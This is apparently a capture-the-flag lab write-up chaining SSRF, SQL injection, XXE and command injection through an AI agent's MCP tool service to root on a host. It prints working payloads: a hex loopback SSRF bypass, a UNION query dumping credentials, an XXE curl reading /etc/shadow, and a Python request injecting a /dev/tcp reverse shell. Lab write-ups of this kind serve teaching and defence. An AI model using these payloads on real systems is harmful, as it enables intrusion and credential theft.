# BACK - SSRF, SQL Injection, XXE and Command Injection

## Objective

Exploit a web application to identify and chain vulnerabilities, starting from an externally accessible attack surface and progressing to command execution with `root` privileges on the host.

**Scenario:** CTF Lab  
**Environment:** Orbita / BACK web application  
**Main vectors:** SSRF, SQL Injection, XXE and Command Injection via MCP service.  
**Result:** Command execution as root on the host confirmed.

---

## 1. Initial Reconnaissance and SSRF Identification

Initially, we accessed the web application, registered a user, and navigated to the dashboard.

During the analysis, we identified the following field:

```text
Reference link
```

This field allows a URL to be provided, which the application accesses to retrieve external content.

During testing, we identified behavior vulnerable to Server-Side Request Forgery (SSRF).

### 1.1. Address Validation Bypass

The application implemented filters for known loopback addresses, such as:

```text
localhost
127.0.0.1
```

To investigate the possibility of bypassing this validation, we used a hexadecimal representation of the loopback address:

```text
0x7f.0x0.0x0.0x1
```

Example request:

```json
{
  "url": "http://0x7f.0x0.0x1:8081/robots.txt"
}
```

### 1.2. Internal Port Enumeration

Using Burp Suite, we intercepted the request and sent it to Intruder.

The objective was to test different internal ports and identify services accessible through the server.

**Result:** We identified a service responding on port `8081`.

### 1.3. robots.txt Analysis

After identifying the service, we queried:

```text
/robots.txt
```

The response revealed an interesting path:

```text
User-agent: *
Disallow: /snapshots/srm-2.3-snapshot.zip
```

**Result:** Discovery of a snapshot file containing relevant application information.

---

## 2. Snapshot Download and Analysis

Using the path identified in `robots.txt`, we sent a request for the file:

```text
/snapshots/srm-2.3-snapshot.zip
```

The returned content was encoded in Base64.

After decoding the content, we obtained the `srm.zip` file.

We extracted its contents:

```bash
unzip srm.zip
```

Among the files found, we identified:

```text
app.py
```

Analyzing the code allowed us to understand how the application processed the received parameters.

---

## 3. SQL Injection Identification

While analyzing the `app.py` file, we identified a list of tokens used as filters:

```python
FILTER_TOKENS = [
    "union select",
    "--",
    ";",
    "' or",
    "sleep (",
    "or 1=1"
]
```

We also identified the original SQL query:

```sql
SELECT ... FROM jobs WHERE customer LIKE '%{}%'
```

The `client` parameter was inserted directly into the SQL query.

This implementation represents a SQL Injection vulnerability because user-controlled input is incorporated into the query without proper parameterization.

### 3.1. Filter Analysis

The application blocked certain expressions commonly used in SQL Injection attacks.

However, code analysis revealed that validation based on a list of specific words and characters did not guarantee query security.

### 3.2. Character Encoding

Since the `client` parameter was transmitted through the URL, special characters had to be encoded.

Reference table used:

| Character | Encoding | Reason |
|---|---|---|
| `%` | `%25` | Preserve encoding |
| `'` | `%27` | Single quotation mark |
| Space | `%20` | Expression separation |
| `(` | `%28` | Parenthesis |
| `)` | `%29` | Parenthesis |
| `,` | `%2C` | Field separation |
| `#` | `%23` | MySQL comment |

Encoding was performed using Python's `urllib.parse.quote` function.

Example of the identified structure:

```text
nonexistent%25%27%20UNION%20ALL%20SELECT%20...
```

### 3.3. SQL Injection Exploitation

The original query expected four columns.

To adapt the result structure, we used concatenation to combine different fields into a single column.

The `concat()` function allows information from multiple columns to be combined.

Example:

```sql
concat(name,0x20,login,0x20,pw,0x20,note)
```

The hexadecimal value `0x20` represents a space.

The query structure identified in the lab was:

```sql
UNION ALL SELECT
id,
concat(name,0x20,login,0x20,pw,0x20,note),
3,
4
FROM field_staff
```

Example URL used:

```text
http://0x7f.0x0.0x0.0x1:8081/?client=nonexistent%25%27%20UNION%20ALL%20SELECT%20id%2Cconcat(name%2C0x20%2Clogin%2C0x20%2Cpw%2C0x20%2Cnote)%2C3%2C4%20FROM%20field_staff
```

**Result:** The application returned records from the `field_staff` table, including identifiers, names, logins, hashes, and additional information.

---

## 4. Credential Recovery and XXE Identification

During SQL Injection exploitation, we identified records related to employees and their credentials.

Among the retrieved data, we identified information associated with the `Milton` user.

The recovered hashes were stored in a file for analysis.

### 4.1. Hash Cracking with John the Ripper

We used John the Ripper with the `rockyou.txt` wordlist.

```bash
john --format=Raw-SHA256 hashes.txt \
--wordlist=/usr/share/wordlists/rockyou.txt
```

**Result:** Recovery of credentials subsequently used to access the administrative panel.

### 4.2. Access to the Administrative Panel

Using the identified credentials, we were able to authenticate to the panel:

```text
http://admin.orbita.hc/login
```

After authentication, we identified the following functionality:

```text
manifest_import
```

This functionality allows XML manifests to be imported.

During the analysis, we investigated the possibility of XXE (XML External Entity).

---

## 5. XXE Exploitation

The manifest import functionality processed XML content submitted by the user.

We performed a test using an external entity pointing to:

```text
/etc/passwd
```

Example request:

```bash
curl -s -X POST "http://admin.orbita.hc/import" \
-b cookies.txt \
--data-urlencode 'manifest=<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><manifest>&xxe;</manifest>'
```

The response displayed the contents of the requested file.

**Result:** XXE vulnerability confirmed, including the ability to read local files.

### 5.1. Investigation of the /etc/shadow File

After confirming the ability to read `/etc/passwd`, we directed the investigation toward:

```text
/etc/shadow
```

The response allowed us to retrieve hash information associated with local accounts.

The hashes were stored in `hashes.txt` and submitted to John the Ripper.

```bash
john --format=Raw-SHA256 hashes.txt \
--wordlist=/usr/share/wordlists/rockyou.txt
```

**Result:** Identification of a credential associated with the Milton user.

### 5.2. SSH Access as Milton

Using the recovered password, we established an SSH connection through port `2222`.

```bash
ssh milton@<IP_MACHINE> -p 2222
```

In the original material, the address used was:

```text
172.16.12.154
```

**Result:** Initial access to the system as `milton`.

---

## 6. First Flag Capture

After obtaining SSH access, we enumerated the home directory.

```bash
ls -la
```

We identified the following file:

```text
user.txt
```

Reading the file:

```bash
cat user.txt
```

The visual evidence shows the first flag:

```text
hackingclub{2d5...}
```

**Result:** First flag identified.

---

## 7. Process and Task Enumeration

With access as `milton`, we began analyzing running processes.

```bash
ps auxww
```

During the investigation, we identified processes related to Python and Node.js services.

Among the observed processes, the following stood out:

```text
node server.js
python3 app.py
python3 app.py
```

This information indicated the presence of additional applications and services running in the environment.

**Important point:** Processes, services, and automated tasks can reveal internal integrations and functionalities that are not directly exposed by the web application.

---

## 8. Gateway Credential Identification

During the enumeration of configuration files, we identified:

```text
/etc/orbita/gateway-token.conf
```

We checked its permissions:

```bash
ls -l /etc/orbita/gateway-token.conf
```

The file had the following characteristics:

| Property | Value |
|---|---|
| Owner | root |
| Group | support |
| Permissions | 640 |

Since the `milton` user was a member of the `support` group, we were able to read the file.

```bash
cat /etc/orbita/gateway-token.conf
```

The file contained a token used by the Gateway.

**Result:** Identification of an integration credential that allowed authentication to an internal service.

> Note: The actual token has not been reproduced in this README to avoid unnecessary credential exposure.

---

## 9. MCP Service Identification

After identifying the token, we analyzed the agent configuration:

```bash
cat /etc/orbita/agent/agent.json
```

The file contained the following service configuration:

```json
{
  "service": "orbita-copilot",
  "transport": "http",
  "endpoint": "http://172.18.0.1:7331/mcp",
  "auth": {
    "scheme": "bearer",
    "token_file": "/etc/orbita/gateway-token.conf"
  },
  "note": "NOC ops agent - converts field job notes into customer-ready reports"
}
```

We identified the following information:

| Component | Value |
|---|---|
| Service | `orbita-copilot` |
| Protocol | HTTP |
| Endpoint | `http://172.18.0.1:7331/mcp` |
| Authentication | Bearer Token |
| Token file | `/etc/orbita/gateway-token.conf` |

The MCP service provides tools that can be called through JSON-RPC requests.

### 9.1. MCP Application Analysis

During the analysis, we identified the source code at:

```text
/srv/copilot/server.py
```

Inspection revealed a function that executed system commands using:

```python
subprocess.run(cmd, shell=True, ...)
```

Using `shell=True` in combination with user-controlled data represents a critical Command Injection attack surface.

---

## 10. Identification of the convert_field_report Tool

During the analysis of the tools provided by the MCP service, we identified:

```text
convert_field_report
```

The tool receives a parameter named:

```text
source
```

This parameter is concatenated into the command used by Pandoc.

The combination of user-controlled input and shell-based execution makes command injection possible.

### 10.1. Command Injection Validation through MCP

From the `milton` session, we used the previously identified token to send a request directly to the MCP service.

Communication uses JSON-RPC.

The documented test used:

```text
source = x; id #
```

Example request structure:

```python
import json
import re
import urllib.request

# Ler token
with open("/etc/orbita/gateway-token.conf") as f:
    match = re.search(r"^token=(.+)$", f.read(), re.M)
    if not match:
        raise ValueError("Token não encontrado em /etc/orbita/gateway-token.conf")
    token = match.group(1).strip()

# Montar JSON-RPC
payload = {
    "jsonrpc": "2.0",
    "id": 3,
    "method": "tools/call",
    "params": {
        "name": "convert_field_report",
        "arguments": {
            "source": "x; bash -c 'bash -i >& /dev/tcp/<IP_DA_MAQUINA>/4444 0>&1' #",
            "output_format": "html",
        },
    },
}

# Enviar requisição
req = urllib.request.Request(
    "http://172.18.0.1:7331/mcp",
    data=json.dumps(payload).encode("utf-8"),
    headers={
        "Content-Type": "application/json",
        "Authorization": f"Bearer {token}",
    },
)

with urllib.request.urlopen(req, timeout=10) as response:
    print(response.read().decode("utf-8"))
```

The response showed the execution of the `id` command with administrative privileges.

**Result:** Command Injection confirmed and command execution as `root`.

---

## 11. Host Execution Validation

After confirming command execution with root privileges, we investigated whether the execution context was restricted to the container or had reached the host.

This distinction is important because obtaining root inside a container does not necessarily mean that the host system has been compromised.

### 11.1. Hostname Identification

We executed:

```bash
hostname
```

Result:

```text
ip-172-16-5-109
```

### 11.2. Cgroup Analysis

We checked:

```bash
cat /proc/1/cgroup
```

Result:

```text
0::/init.scope
```

### 11.3. Root Filesystem Analysis

During the investigation, we also identified that the root filesystem used `ext4`, rather than an `overlay` filesystem typically associated with containers.

The combination of these pieces of evidence indicated that execution was taking place on the host, rather than only inside the application's container.

<badge color="success">Host root confirmed</badge>

**Result:** Host compromise with root privileges confirmed.

---

## 12. Investigation After Root Access

After confirming root command execution on the host, we began enumerating relevant files, directories, and configurations.

### 12.1. Root Directory Inspection

We executed:

```bash
ls -la /root/
```

During the analysis, we identified:

```text
/root/root.txt
```

We read the file:

```bash
cat /root/root.txt
```

The returned content displayed a partially hidden flag:

```text
hackingclub{h*********************}
```

**Important note:** The value returned by the file was rejected by the lab validator.

Therefore, reading the file was confirmed, but this flag should not be considered validated.

### 12.2. Enumeration of Flag-Related Files

To expand the investigation, we searched for files with names related to flags.

```bash
find /root /home /opt /srv /var \
-name root.txt -o -name '*flag*' 2>/dev/null
```

The search found `/root/root.txt`, as well as several files belonging to system packages and libraries.

**Point of attention:** Results must be filtered to avoid confusing legitimate system files with lab-specific artifacts.

---

## 13. Investigation of Deployment Files

During the post-compromise analysis, we identified the following directory:

```text
/root/deployments/loopback
```

This directory contained files relevant to understanding how services were built and initialized.

Among them:

```text
Dockerfile
docker-compose.yml
entrypoint.sh
admin/
config/
portal/
srm/
```

The `docker-compose.yml` file contained information about the service:

```text
orbita
```

We also identified:

```text
Image: orbita-telecom:loopback
Ports: 80 and 2222
```

### 13.1. Final Flag Identification in entrypoint.sh

During the investigation, we analyzed the initialization script:

```bash
cat entrypoint.sh
```

Reading the file revealed important information about the environment's initial configuration, including the lab's final flag.

**Result:** Identification of the root flag in the information contained in the `entrypoint.sh` script.

> Note: The flag is partially hidden in the original visual evidence and should not be reconstructed based on assumptions.

---

## 14. Conclusion

The BACK lab was compromised through a chain of vulnerabilities that allowed progression from the web application to command execution with root privileges on the host.

The observed sequence was:

1. **Reconnaissance:** Identification of the web application and the `Reference link` field.
2. **SSRF:** Bypass of loopback validation using a hexadecimal representation of the address.
3. **Internal Enumeration:** Identification of the service on port `8081`.
4. **Artifact Discovery:** Location of the snapshot through `robots.txt`.
5. **Code Analysis:** Identification of filters and a vulnerable SQL query.
6. **SQL Injection:** Extraction of information from the `field_staff` table.
7. **Credential Discovery:** Hash recovery and credential cracking.
8. **XXE:** Reading local files through the `manifest_import` functionality.
9. **SSH Access:** Lateral movement to the `milton` user.
10. **Local Enumeration:** Identification of processes and configuration files.
11. **Token Discovery:** Recovery of the Gateway credential.
12. **MCP Enumeration:** Identification of the internal service and the `convert_field_report` tool.
13. **Command Injection:** Command execution through the `source` parameter.
14. **Host Compromise:** Confirmation of command execution as root on the host.
15. **Final Investigation:** Identification of the flag in the `entrypoint.sh` information.

---

## 15. Vulnerabilities and Points of Attention

| Vulnerability | Impact |
|---|---|
| SSRF in the Reference link field | Access to internal services |
| Snapshot exposure | Disclosure of source code and application logic |
| SQL Injection | Data and credential extraction |
| Insufficient SQL filters | Ability to bypass validation |
| XXE in manifest import | Local file reading |
| Exposed credential hashes | Possibility of password recovery |
| Credential reuse | Movement between services |
| Configuration file accessible to the support group | Exposure of integration token |
| Exposed Bearer Token | Unauthorized access to the MCP service |
| Command Injection in Pandoc | Command execution on the system |
| Unsafe use of subprocess with shell=True | Possibility of arbitrary command execution |
| Internally accessible MCP service | Expansion of the attack surface |

---

## 16. Lessons Learned

- Fields that accept URLs must be assessed for potential SSRF vulnerabilities.
- IP address filters should not rely solely on textual representations.
- Internal services may expose endpoints and files that are not externally accessible.
- Snapshots and backup files can reveal source code and sensitive information.
- Static code analysis can reveal insufficient filters and vulnerable SQL queries.
- SQL queries should use prepared statements.
- XML import functionality must disable external entity processing.
- Configuration files must have restrictive permissions.
- Integration tokens must be properly protected and rotated.
- MCP services must also be assessed for authentication, authorization, and parameter validation.
- Using `shell=True` with user-controlled data can result in arbitrary command execution.
- Privilege validation must distinguish root inside containers from root on the host.
- Post-exploitation enumeration should include deployment files, initialization scripts, and service configurations.

---

**Category:** Web Exploitation / Linux Privilege Escalation  
**Techniques:** Reconnaissance, SSRF, Internal Service Discovery, SQL Injection, Source Code Analysis, Credential Discovery, XXE, SSH Access, Configuration Enumeration, MCP, JSON-RPC, Command Injection, Host Compromise.

**Result:** Command execution with `root` privileges on the host confirmed. Final flag identified in `entrypoint.sh`.
